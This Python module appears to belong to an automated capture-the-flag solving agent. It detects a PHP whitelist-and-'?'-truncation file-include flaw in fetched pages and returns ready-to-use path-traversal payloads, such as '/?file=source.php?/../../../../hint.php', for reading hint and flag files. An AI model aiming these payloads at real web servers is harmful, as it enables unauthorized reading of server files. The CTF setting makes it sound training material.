"""file-inclusion 技能的分析器：白名单 + '?' 截断（checkFile/mb_substr）→ 给出精确下一步。

放在技能目录而非 utils/facts.py：这是文件包含专属语义。
产出（正向）：当观察里出现 whitelist + mb_substr/mb_strpos + include $_REQUEST['file']
（白名单 '?' 截断文件包含）时，直接给出两段可执行 payload。
"""

from __future__ import annotations

import re
from typing import Any, Dict, List

# 白名单 + '?' 截断 include 的特征
WHITELIST_INCLUDE_RE = re.compile(
    r"(?i)(whitelist\s*=|mb_substr|mb_strpos|checkFile|\$_REQUEST\['file'\]|include\s+\$_REQUEST)")


def _observation_text(item: Dict[str, Any]) -> str:
    tr = item.get("tool_result")
    text = str(tr.get("output") or "") if isinstance(tr, dict) else str(item.get("observation") or "")
    # 高亮源码页带 <span> 标签会拆开 include $_REQUEST / whitelist = [，先剥标签再匹配；
    # 但保留 href/action/src 属性值（如 ?file=flag.php），别把入口线索一并删掉。
    text = re.sub(r"<[^>]*?(?:href|action|src)\s*=\s*[\"']([^\"']+)[\"'][^>]*>", r" \1 ", text, flags=re.IGNORECASE)
    text = re.sub(r"<[^>]+>", " ", text)
    text = (text.replace("&nbsp;", " ").replace("&lt;", "<").replace("&gt;", ">")
            .replace("&quot;", '"').replace("&amp;", "&"))
    return re.sub(r"\s+", " ", text)


def _whitelist_trim_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    for item in history or []:
        if item.get("action") != "http_request" or item.get("observation") is None:
            continue
        text = _observation_text(item)
        if not WHITELIST_INCLUDE_RE.search(text):
            continue
        # 确认为"白名单截断"文件包含：同时有 mb_substr/mb_strpos 与 include/whitelist
        if not ("mb_substr" in text or "mb_strpos" in text):
            continue
        return [{
            "id": "file-inc-whitelist-trim",
            "text": (
                "[文件包含] 检测到白名单 + '?' 截断的 include（checkFile/mb_substr）。请照下面做，端点用**根路径 /`?file=`**：\n"
                "  1) 先读 hint 拿 flag 文件名：直接 `GET /hint.php`（或 `/?file=source.php?/../../../../hint.php`）\n"
                "  2) 再用根路径读 flag：`GET /?file=source.php?/../../../../<flag文件名>`（如 ffffllllaaaagggg）\n"
                "注意：`source.php` 是 file 的**值**里 '?' 前的白名单成员，不是 URL 前缀；不要把 file= 打在 /source.php 上。"
            ),
            "data": {"endpoint": "GET /?file=...", "prefix": "source.php?/../../.."},
        }]
    return []


def analyze(history: List[Dict[str, Any]], facts: Dict[str, Any]) -> List[Dict[str, Any]]:
    return _whitelist_trim_note(list(history or []))
